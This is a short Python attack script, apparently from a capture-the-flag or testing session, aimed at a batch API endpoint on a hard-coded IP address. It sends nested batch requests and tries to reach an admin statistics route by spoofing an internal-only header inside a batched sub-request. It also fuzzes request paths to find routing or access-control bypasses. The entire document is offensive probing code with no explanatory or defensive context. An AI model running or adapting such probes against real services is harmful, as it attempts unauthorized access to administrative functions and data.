# -*- coding: utf-8 -*-
import json, requests, urllib3
urllib3.disable_warnings()
B = "http://110.42.47.164:32092/lp-json/lp/v2"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})


def post(path, obj, label=""):
    r = S.post(B + path, json=obj, timeout=25)
    print("--- %s [%s]" % (label, r.status_code))
    try:
        print(json.dumps(r.json(), ensure_ascii=False)[:1500])
    except Exception:
        print(r.text[:600])


post("/batch", {"requests": [{"path": "/lp-json/lp/v2/batch", "method": "POST",
                              "body": {"requests": [{"path": "/lp-json/lp/v2/ping?echo=nested"}]}}]}, "nested")
post("/batch", {"requests": [{"path": "/lp-json/lp/v2/admin/stats", "headers": {"X-LP-Internal": "1"}}]}, "admin hdr")
for p in ["/lp-json/lp/v2/ping", "//lp-json/lp/v2/ping", "/lp-json/lp/v2/ping#x",
          "/lp-json/lp/v2/ping?a=1&b=2", "?p=1", "/"]:
    post("/batch", {"requests": [{"path": p}]}, "path=%s" % p)
